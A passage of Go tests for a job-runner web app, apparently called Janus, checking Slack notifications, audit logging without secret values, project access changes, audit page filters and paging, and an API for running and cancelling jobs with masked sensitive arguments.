		Trigger:     "Scheduler",
		TriggeredBy: "SYSTEM",
		ExitCode:    1,
		OutputTail:  "disk full\n```not a fence```",
	}, server.URL)
	if err != nil {
		t.Fatal(err)
	}
	bodies := received.all()
	if len(bodies) != 1 {
		t.Fatalf("slack received %d messages, want 1", len(bodies))
	}
	var payload notification_sender.SlackPayload
	if err := json.Unmarshal([]byte(bodies[0]), &payload); err != nil {
		t.Fatal(err)
	}
	text := ""
	for _, block := range payload.Blocks {
		text += block.Text.Text + "\n"
	}
	for _, want := range []string{"Triggered by: SYSTEM via Scheduler", "Exit code: 1", "Duration: 2s", "disk full"} {
		if !strings.Contains(text, want) {
			t.Errorf("slack message is missing %q:\n%s", want, text)
		}
	}
	// The output sits in one code block, a fence inside it must not end the block early
	if got := strings.Count(text, "```"); got != 2 {
		t.Errorf("slack message has %d code fences, want 2:\n%s", got, text)
	}
}

// ---- Audit log ----

func TestActionsAreWrittenToTheAuditLog(t *testing.T) {
	client := openSeededTestDB(t, "auditwrites")
	t.Chdir(t.TempDir())
	ctx := context.Background()
	j := createTestJob(t, client, "deploy")
	editor := createTestUser(t, client, "editor@example.com", j.Edges.Project, "Edit")

	rec := postRunForm(t, client, j, editor, url.Values{})
	if rec.Code != http.StatusSeeOther {
		t.Fatalf("run status = %d, want %d", rec.Code, http.StatusSeeOther)
	}
	run := runsOf(t, client, j)[0]
	waitForRun(t, client, run.ID)
	ran := client.Audit.Query().Where(audit.ActionEQ("job.run")).OnlyX(ctx)
	if ran.ActorEmail != editor.Email || ran.ActorID != editor.ID || ran.Source != "web" {
		t.Errorf("run entry actor = %q (%d) via %q, want the editor via web", ran.ActorEmail, ran.ActorID, ran.Source)
	}
	if ran.TargetType != "job" || ran.TargetID != j.ID || ran.TargetName != "deploy" || ran.ProjectID != j.Edges.Project.ID || ran.ProjectName != j.Edges.Project.Name {
		t.Errorf("run entry = %+v, want it to name the job and its project", ran)
	}
	if !strings.Contains(ran.Details, strconv.Itoa(run.ID)) {
		t.Errorf("run entry details = %q, want the run's number %d", ran.Details, run.ID)
	}

	// Editing the script is recorded as a change to the script, never with its content
	e := echo.New()
	registerRenderer(e, Config{})
	c, rec := formContext(e, "/", url.Values{"name": {j.Name}, "script": {"#!/bin/bash\necho TOP-SECRET-LOGIC\n"}}, editor.ID)
	c.Set("email", editor.Email)
	jobParams(c, j)
	if err := formEditJob(client)(c); err != nil {
		t.Fatal(err)
	}
	if rec.Code != http.StatusSeeOther {
		t.Fatalf("edit status = %d, want %d", rec.Code, http.StatusSeeOther)
	}
	edited := client.Audit.Query().Where(audit.ActionEQ("job.edit")).OnlyX(ctx)
	if !strings.Contains(edited.Details, "script") || strings.Contains(edited.Details, "TOP-SECRET-LOGIC") {
		t.Errorf("edit entry details = %q, want it to say the script changed without quoting it", edited.Details)
	}

	// The entry outlives the job it is about
	c, rec = formContext(e, "/", url.Values{}, editor.ID)
	c.Set("email", editor.Email)
	jobParams(c, j)
	if err := hookDeleteJob(client)(c); err != nil {
		t.Fatal(err)
	}
	if rec.Code != http.StatusSeeOther {
		t.Fatalf("delete status = %d, want %d", rec.Code, http.StatusSeeOther)
	}
	deleted := client.Audit.Query().Where(audit.ActionEQ("job.delete")).OnlyX(ctx)
	if deleted.TargetName != "deploy" || deleted.ActorEmail != editor.Email {
		t.Errorf("delete entry = %+v, want the editor deleting deploy", deleted)
	}
	if got := client.Audit.Query().CountX(ctx); got != 3 {
		t.Errorf("audit log has %d entries, want 3", got)
	}
}

func TestSecretValuesNeverReachTheAuditLog(t *testing.T) {
	client := openSeededTestDB(t, "auditsecrets")
	ctx := context.Background()
	j := createTestJob(t, client, "deploy")
	admin := createTestUser(t, client, "boss@example.com", j.Edges.Project, "Edit")
	e := echo.New()
	registerRenderer(e, Config{})
	c, rec := formContext(e, "/", url.Values{"name": {"DB_PASSWORD"}, "value": {"correct-horse-battery"}}, admin.ID)
	c.Set("email", admin.Email)
	c.SetParamNames("id")
	c.SetParamValues(strconv.Itoa(j.Edges.Project.ID))
	if err := formProjectAddSecret(client)(c); err != nil {
		t.Fatal(err)
	}
	if rec.Code != http.StatusSeeOther {
		t.Fatalf("add secret status = %d, want %d", rec.Code, http.StatusSeeOther)
	}
	entry := client.Audit.Query().Where(audit.ActionEQ("secret.create")).OnlyX(ctx)
	if entry.TargetName != "DB_PASSWORD" {
		t.Errorf("entry names %q, want DB_PASSWORD", entry.TargetName)
	}
	raw, _ := json.Marshal(entry)
	if strings.Contains(string(raw), "correct-horse-battery") {
		t.Errorf("the audit entry contains the secret's value: %s", raw)
	}
}

func TestChangingProjectAccessIsAuditedOnlyWhenItChanges(t *testing.T) {
	client := openSeededTestDB(t, "auditaccess")
	ctx := context.Background()
	j := createTestJob(t, client, "deploy")
	p := j.Edges.Project
	target := createTestUser(t, client, "newhire@example.com", p, "")
	admin := createTestUser(t, client, "boss@example.com", p, "Edit")
	save := func(access string) {
		// The page posts every project, as the form does
		form := url.Values{}
		for _, project := range client.Project.Query().AllX(ctx) {
			form.Set(strconv.Itoa(project.ID), "None")
		}
		form.Set(strconv.Itoa(p.ID), access)
		c, rec := formContext(echo.New(), "/", form, admin.ID)
		c.Set("email", admin.Email)
		c.SetParamNames("id")
		c.SetParamValues(strconv.Itoa(target.ID))
		if err := formUpdateUserPermissions(client)(c); err != nil {
			t.Fatal(err)
		}
		if rec.Code != http.StatusSeeOther {
			t.Fatalf("status = %d, want %d", rec.Code, http.StatusSeeOther)
		}
	}
	save("View")
	save("View")
	entries := client.Audit.Query().Where(audit.ActionEQ("user.set_project_access")).AllX(ctx)
	if len(entries) != 1 {
		t.Fatalf("%d access entries after granting once and saving again unchanged, want 1", len(entries))
	}
	if entries[0].TargetName != target.Email || entries[0].ProjectName != p.Name || entries[0].Details != "Access changed from no access to run jobs" {
		t.Errorf("entry = %+v, want the new hire being given run access to the project", entries[0])
	}
	if !canUserRunProject(client, target.ID, p.ID) || canUserEditProject(client, target.ID, p.ID) {
		t.Errorf("the new hire should be able to run jobs in the project and not edit them")
	}
}

func TestAuditPageFiltersAndPages(t *testing.T) {
	client := openSeededTestDB(t, "auditpage")
	ctx := context.Background()
	add := func(actor string, action string, target string, at time.Time) {
		client.Audit.Create().SetActorEmail(actor).SetAction(action).SetTargetType("job").SetTargetName(target).
			SetProjectName("ops").SetCreatedAt(at).SaveX(ctx)
	}
	now := time.Now()
	add("pat@example.com", "job.run", "nightly-backup", now.Add(-time.Hour))
	add("sam@example.com", "job.edit", "nightly-backup", now.Add(-2*time.Hour))
	add("sam@example.com", "job.run", "rotate-keys", now.AddDate(0, 0, -10))
	e := echo.New()
	registerRenderer(e, Config{})
	page := func(query string) string {
		req := httptest.NewRequest(http.MethodGet, "/audit?"+query, nil)
		rec := httptest.NewRecorder()
		c := e.NewContext(req, rec)
		c.Set("globalRole", "admin")
		if err := renderAuditPage(client)(c); err != nil {
			t.Fatal(err)
		}
		if rec.Code != http.StatusOK {
			t.Fatalf("audit page ?%s: status = %d, want 200", query, rec.Code)
		}
		return rec.Body.String()
	}
	tests := []struct {
		name  string
		query string
		want  []string
		not   []string
	}{
		{name: "everything", query: "", want: []string{"pat@example.com", "sam@example.com", "rotate-keys", "Ran job", "Edited job"}},
		{name: "by person", query: "actor=PAT", want: []string{"pat@example.com"}, not: []string{"sam@example.com"}},
		{name: "by action", query: "action=job.edit", want: []string{"sam@example.com", "nightly-backup"}, not: []string{"pat@example.com", "rotate-keys"}},
		{name: "by job name", query: "q=rotate", want: []string{"rotate-keys"}, not: []string{"nightly-backup"}},
		{name: "by date", query: "from=" + now.AddDate(0, 0, -1).Format("2006-01-02"), want: []string{"nightly-backup"}, not: []string{"rotate-keys"}},
		{name: "up to a date", query: "to=" + now.AddDate(0, 0, -5).Format("2006-01-02"), want: []string{"rotate-keys"}, not: []string{"nightly-backup"}},
		{name: "no match", query: "q=nothing-like-this", want: []string{"Nothing in the audit log matches these filters."}, not: []string{"pat@example.com"}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			body := page(tt.query)
			// The filter form repeats the filter's own text, so only look at the table
			table := body[strings.Index(body, "<tbody>"):]
			for _, want := range tt.want {
				if !strings.Contains(table, want) {
					t.Errorf("page is missing %q", want)
				}
			}
			for _, not := range tt.not {
				if strings.Contains(table, not) {
					t.Errorf("page should not show %q", not)
				}
			}
		})
	}

	// More entries than fit on a page: the second page is linked with the filter kept
	for i := 0; i < auditPageSize+5; i++ {
		add("bulk@example.com", "job.run", "bulk-"+strconv.Itoa(i), now.Add(-time.Duration(i)*time.Minute))
	}
	first := page("actor=bulk")
	if !strings.Contains(first, "Showing 1–50 of 55") {
		t.Errorf("first page does not say it shows 1–50 of 55")
	}
	if !strings.Contains(first, `href="/audit?actor=bulk&amp;page=2"`) {
		t.Errorf("first page has no link to the second page that keeps the filter")
	}
	second := page("actor=bulk&page=2")
	if !strings.Contains(second, "Showing 51–55 of 55") || !strings.Contains(second, "bulk-54") || strings.Contains(second, "bulk-10<") {
		t.Errorf("second page does not show the last five entries")
	}
}

// ---- Job API ----

// apiCall calls an API handler as a user, the way the router would after checking their key
func apiCall(t *testing.T, handler echo.HandlerFunc, u *ent.User, method string, id int, query string, body string) (*httptest.ResponseRecorder, string) {
	t.Helper()
	e := echo.New()
	var reader io.Reader
	if body != "" {
		reader = strings.NewReader(body)
	}
	req := httptest.NewRequest(method, "/api/v1/x?"+query, reader)
	if body != "" {
		req.Header.Set(echo.HeaderContentType, echo.MIMEApplicationJSON)
	}
	rec := httptest.NewRecorder()
	c := e.NewContext(req, rec)
	c.Set("userID", u.ID)
	c.Set("email", u.Email)
	c.SetParamNames("id")
	c.SetParamValues(strconv.Itoa(id))
	if err := handler(c); err != nil {
		t.Fatal(err)
	}
	return rec, rec.Body.String()
}

func TestJobAPIRunsAJobAndReportsTheResult(t *testing.T) {
	client := openSeededTestDB(t, "apirun")
	t.Chdir(t.TempDir())
	ctx := context.Background()
	config := Config{ServerURL: "https://janus.example.com"}
	j := createTestJob(t, client, "greet")
	client.Job.UpdateOne(j).
		SetScript("#!/bin/bash\necho \"hello $JANUS_ARG_NAME, token $JANUS_ARG_TOKEN\"\n").
		SetArguments([]schema.JobArgument{
			{Name: "NAME", Type: "string", AllowedValues: []string{"world", "team"}, DefaultValue: "world"},
			{Name: "TOKEN", Type: "string", DefaultValue: "default-token", Sensitive: true},
		}).ExecX(ctx)
	member := createTestUser(t, client, "member@example.com", j.Edges.Project, "View")
	outsider := createTestUser(t, client, "outsider@example.com", j.Edges.Project, "")

	// Listing and reading the job: its arguments, never its script or a sensitive default
	rec, body := apiCall(t, apiGetProjectJobs(client), member, http.MethodGet, j.Edges.Project.ID, "", "")
	var jobs []APIJob
	if err := json.Unmarshal([]byte(body), &jobs); err != nil || rec.Code != http.StatusOK || len(jobs) != 1 || jobs[0].ID != j.ID {
		t.Fatalf("list jobs: status = %d body = %s, want this one job", rec.Code, body)
	}
	rec, body = apiCall(t, apiGetJob(client), member, http.MethodGet, j.ID, "", "")
	if rec.Code != http.StatusOK {
		t.Fatalf("get job: status = %d, want 200", rec.Code)
	}
	if strings.Contains(body, "JANUS_ARG_NAME") || strings.Contains(body, "default-token") {
		t.Errorf("get job returned the script or a sensitive default: %s", body)
	}
	var got APIJob
	if err := json.Unmarshal([]byte(body), &got); err != nil {
		t.Fatal(err)
	}
	if len(got.Arguments) != 2 || got.Arguments[0].DefaultValue != "world" || !got.Arguments[1].HasDefault || got.Arguments[1].DefaultValue != "" {
		t.Errorf("job arguments = %+v, want NAME with its default and TOKEN with its default hidden", got.Arguments)
	}

	// Values the job does not allow are refused before anything runs
	for name, payload := range map[string]string{
		"value outside the allowed list": `{"arguments": {"NAME": "everyone"}}`,
		"argument the job does not have": `{"arguments": {"NAMES": "team"}}`,
		"body that is not JSON":          `NAME=team`,
	} {
		if rec, body := apiCall(t, apiRunJob(client, config), member, http.MethodPost, j.ID, "", payload); rec.Code != http.StatusBadRequest {
			t.Errorf("run with %s: status = %d body = %s, want %d", name, rec.Code, body, http.StatusBadRequest)
		}
	}
	if got := len(runsOf(t, client, j)); got != 0 {
		t.Fatalf("job has %d runs after only refused requests, want 0", got)
	}

	rec, body = apiCall(t, apiRunJob(client, config), member, http.MethodPost, j.ID, "", `{"arguments": {"NAME": "team", "TOKEN": "tok-12345"}}`)
	if rec.Code != http.StatusAccepted {
		t.Fatalf("run: status = %d body = %s, want %d", rec.Code, body, http.StatusAccepted)
	}
	if strings.Contains(body, "tok-12345") {
		t.Errorf("run response repeats a sensitive value: %s", body)
	}
	var started APIRun
	if err := json.Unmarshal([]byte(body), &started); err != nil {
		t.Fatal(err)
	}
	if started.Status != "running" || started.Trigger != triggerAPI || started.TriggeredBy != member.Email || started.JobID != j.ID {
		t.Errorf("started run = %+v, want a running API run by the member", started)
	}
	if want := "https://janus.example.com/projects/" + strconv.Itoa(j.Edges.Project.ID) + "/jobs/" + strconv.Itoa(j.ID) + "/run/" + strconv.Itoa(started.ID); started.URL != want {
		t.Errorf("run url = %q, want %q", started.URL, want)
	}
	waitForRun(t, client, started.ID)

	rec, body = apiCall(t, apiGetRun(client, config), member, http.MethodGet, started.ID, "", "")
	var finished APIRun
	if err := json.Unmarshal([]byte(body), &finished); err != nil || rec.Code != http.StatusOK {
		t.Fatalf("get run: status = %d body = %s", rec.Code, body)
	}
	if finished.Status != "success" || finished.Output == nil || *finished.Output != "hello team, token ****" {
		t.Errorf("finished run status = %q output = %v, want success with the masked output", finished.Status, finished.Output)
	}
	if len(finished.Parameters) != 2 || finished.Parameters[0].Value != "team" || finished.Parameters[1].Value != maskedValue {
		t.Errorf("run parameters = %+v, want NAME=team and TOKEN masked", finished.Parameters)
	}

	rec, body = apiCall(t, apiGetJobRuns(client, config), member, http.MethodGet, j.ID, "limit=5", "")
	var runs []APIRun
	if err := json.Unmarshal([]byte(body), &runs); err != nil || rec.Code != http.StatusOK || len(runs) != 1 || runs[0].ID != started.ID || runs[0].Output != nil {
		t.Errorf("list runs: status = %d body = %s, want the one run without its output", rec.Code, body)
	}
	if rec, _ := apiCall(t, apiGetJobRuns(client, config), member, http.MethodGet, j.ID, "limit=5000", ""); rec.Code != http.StatusBadRequest {
		t.Errorf("list runs with limit=5000: status = %d, want %d", rec.Code, http.StatusBadRequest)
	}

	// Cancelling a run that is over is a conflict, not a silent success
	if rec, _ := apiCall(t, apiCancelRun(client, config), member, http.MethodPost, started.ID, "", ""); rec.Code != http.StatusConflict {
		t.Errorf("cancel a finished run: status = %d, want %d", rec.Code, http.StatusConflict)
	}

	// Someone outside the project learns nothing, not even that the job exists
	for name, call := range map[string]func() *httptest.ResponseRecorder{
		"list jobs": func() *httptest.ResponseRecorder {
			rec, _ := apiCall(t, apiGetProjectJobs(client), outsider, http.MethodGet, j.Edges.Project.ID, "", "")
			return rec
		},
		"get job": func() *httptest.ResponseRecorder {
			rec, _ := apiCall(t, apiGetJob(client), outsider, http.MethodGet, j.ID, "", "")
			return rec
		},
		"run job": func() *httptest.ResponseRecorder {
			rec, _ := apiCall(t, apiRunJob(client, config), outsider, http.MethodPost, j.ID, "", "")
			return rec
		},
		"list runs": func() *httptest.ResponseRecorder {
			rec, _ := apiCall(t, apiGetJobRuns(client, config), outsider, http.MethodGet, j.ID, "", "")
			return rec
		},
		"get run": func() *httptest.ResponseRecorder {
			rec, _ := apiCall(t, apiGetRun(client, config), outsider, http.MethodGet, started.ID, "", "")
			return rec
		},
		"cancel run": func() *httptest.ResponseRecorder {
			rec, _ := apiCall(t, apiCancelRun(client, config), outsider, http.MethodPost, started.ID, "", "")
			return rec
		},
	} {
		if rec := call(); rec.Code != http.StatusNotFound {
			t.Errorf("non-member %s: status = %d, want %d", name, rec.Code, http.StatusNotFound)
		}
	}
	if got := len(runsOf(t, client, j)); got != 1 {
		t.Errorf("job has %d runs, want 1", got)
	}
	entry := client.Audit.Query().Where(audit.ActionEQ("job.run")).OnlyX(ctx)
	if entry.Source != "api" || entry.ActorEmail != member.Email {
		t.Errorf("audit entry source = %q actor = %q, want the member via the api", entry.Source, entry.ActorEmail)
	}
}

func TestJobAPICancelsARunInProgress(t *testing.T) {
	client := openSeededTestDB(t, "apicancel")
	t.Chdir(t.TempDir())
	config := Config{}
	j := slowJob(t, client, "long")
	member := createTestUser(t, client, "member@example.com", j.Edges.Project, "View")
	_, body := apiCall(t, apiRunJob(client, config), member, http.MethodPost, j.ID, "", "")
	var started APIRun
	if err := json.Unmarshal([]byte(body), &started); err != nil {
		t.Fatal(err)
	}
	waitForOutput(t, started.ID, "started")

	// While it runs, its output so far can be read
	_, body = apiCall(t, apiGetRun(client, config), member, http.MethodGet, started.ID, "", "")
	var running APIRun
	if err := json.Unmarshal([]byte(body), &running); err != nil {
		t.Fatal(err)
	}
	if running.Status != "running" || running.Output == nil || !strings.Contains(*running.Output, "started") {
		t.Errorf("running run status = %q output = %v, want its output so far", running.Status, running.Output)
	}

	rec, body := apiCall(t, apiCancelRun(client, config), member, http.MethodPost, started.ID, "", "")
	var cancelled APIRun
	if err := json.Unmarshal([]byte(body), &cancelled); err != nil || rec.Code != http.StatusOK {
		t.Fatalf("cancel: status = %d body = %s", rec.Code, body)
	}
	if cancelled.Status != "cancelled" || cancelled.Output == nil || !strings.Contains(*cancelled.Output, "Cancelled by member@example.com") {
		t.Errorf("cancelled run status = %q output = %v, want it cancelled by the member", cancelled.Status, cancelled.Output)
	}
	waitForRun(t, client, started.ID)
}

// apiMultipartCall calls an API handler as a user with a multipart/form-data body. fields
// are form values, files maps a part name to the file's content.
func apiMultipartCall(t *testing.T, handler echo.HandlerFunc, u *ent.User, id int, fields map[string]string, files map[string]string) (*httptest.ResponseRecorder, string) {
	t.Helper()
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	for name, value := range fields {
		if err := w.WriteField(name, value); err != nil {
			t.Fatal(err)
		}
	}
	for name, content := range files {
		part, err := w.CreateFormFile(name, "upload.csv")
		if err != nil {
			t.Fatal(err)
		}
		if _, err := part.Write([]byte(content)); err != nil {
			t.Fatal(err)
		}
	}
	if err := w.Close(); err != nil {
		t.Fatal(err)
	}
	e := echo.New()
	req := httptest.NewRequest(http.MethodPost, "/api/v1/x", &buf)
	req.Header.Set(echo.HeaderContentType, w.FormDataContentType())
	rec := httptest.NewRecorder()
	c := e.NewContext(req, rec)
	c.Set("userID", u.ID)
	c.Set("email", u.Email)
	c.SetParamNames("id")
	c.SetParamValues(strconv.Itoa(id))
	if err := handler(c); err != nil {
		t.Fatal(err)
	}
	return rec, rec.Body.String()
}

func TestJobAPIRunsAJobThatNeedsAFile(t *testing.T) {
	client := openSeededTestDB(t, "apifile")
	t.Chdir(t.TempDir())
	ctx := context.Background()
	j := createTestJob(t, client, "import")
	client.Job.UpdateOne(j).
		SetRequiresFileUpload(true).
		SetScript("#!/bin/bash\necho \"importing into $JANUS_ARG_TABLE\"\ncat file\n").
		SetArguments([]schema.JobArgument{{Name: "TABLE", Type: "string", DefaultValue: "users"}}).
		ExecX(ctx)
	member := createTestUser(t, client, "member@example.com", j.Edges.Project, "View")

	// Without a file the job cannot run, and the error says how to send one
	rec, body := apiCall(t, apiRunJob(client, Config{}), member, http.MethodPost, j.ID, "", `{"arguments": {"TABLE": "orders"}}`)
	if rec.Code != http.StatusBadRequest || !strings.Contains(body, "multipart/form-data") {
		t.Errorf("JSON run: status = %d body = %s, want a 400 that explains how to send the file", rec.Code, body)
	}
	rec, body = apiMultipartCall(t, apiRunJob(client, Config{}), member, j.ID, map[string]string{"arguments": `{"TABLE": "orders"}`}, nil)
	if rec.Code != http.StatusBadRequest || !strings.Contains(body, "needs a file") {
		t.Errorf("multipart run without a file: status = %d body = %s, want a 400", rec.Code, body)
	}

	// Mistakes in the request are refused before anything runs
	for name, tc := range map[string]struct {
		fields map[string]string
		files  map[string]string
	}{
		"misspelled file part":           {files: map[string]string{"upload": "a,b"}},
		"unexpected field":               {fields: map[string]string{"TABLE": "orders"}, files: map[string]string{"file": "a,b"}},
		"arguments that are not JSON":    {fields: map[string]string{"arguments": "TABLE=orders"}, files: map[string]string{"file": "a,b"}},
		"argument the job does not have": {fields: map[string]string{"arguments": `{"TABLES": "orders"}`}, files: map[string]string{"file": "a,b"}},
	} {
		if rec, body := apiMultipartCall(t, apiRunJob(client, Config{}), member, j.ID, tc.fields, tc.files); rec.Code != http.StatusBadRequest {
			t.Errorf("run with %s: status = %d body = %s, want %d", name, rec.Code, body, http.StatusBadRequest)
		}
	}
	if got := len(runsOf(t, client, j)); got != 0 {
		t.Fatalf("job has %d runs after only refused requests, want 0", got)
	}

	rec, body = apiMultipartCall(t, apiRunJob(client, Config{}), member, j.ID,
		map[string]string{"arguments": `{"TABLE": "orders"}`},
		map[string]string{"file": "id,total\n1,9.99\n"})
	if rec.Code != http.StatusAccepted {
		t.Fatalf("run: status = %d body = %s, want %d", rec.Code, body, http.StatusAccepted)
	}
	var started APIRun
	if err := json.Unmarshal([]byte(body), &started); err != nil {
		t.Fatal(err)
	}
	if finished := waitForRun(t, client, started.ID); finished.Status != "success" || finished.Output != "importing into orders\nid,total\n1,9.99" {
		t.Errorf("run status = %q output = %q, want success with the file's content", finished.Status, finished.Output)
	}

	// Arguments may be left out of a multipart request, they take their defaults
	rec, body = apiMultipartCall(t, apiRunJob(client, Config{}), member, j.ID, nil, map[string]string{"file": "x"})
	if rec.Code != http.StatusAccepted {
		t.Fatalf("run with defaults: status = %d body = %s, want %d", rec.Code, body, http.StatusAccepted)
	}
	if err := json.Unmarshal([]byte(body), &started); err != nil {
		t.Fatal(err)
	}
	if finished := waitForRun(t, client, started.ID); !strings.HasPrefix(finished.Output, "importing into users") {
		t.Errorf("run output = %q, want the default table", finished.Output)
	}
}

func TestJobAPIRefusesAFileForAJobThatTakesNone(t *testing.T) {
	client := openSeededTestDB(t, "apinofile")
	j := createTestJob(t, client, "greet")
	member := createTestUser(t, client, "member@example.com", j.Edges.Project, "View")
	rec, body := apiMultipartCall(t, apiRunJob(client, Config{}), member, j.ID, nil, map[string]string{"file": "a,b"})
	if rec.Code != http.StatusBadRequest || !strings.Contains(body, "does not take a file") {
		t.Errorf("status = %d body = %s, want a 400 saying the job takes no file", rec.Code, body)
	}
	if got := len(runsOf(t, client, j)); got != 0 {
		t.Errorf("job has %d runs, want 0", got)
	}
}
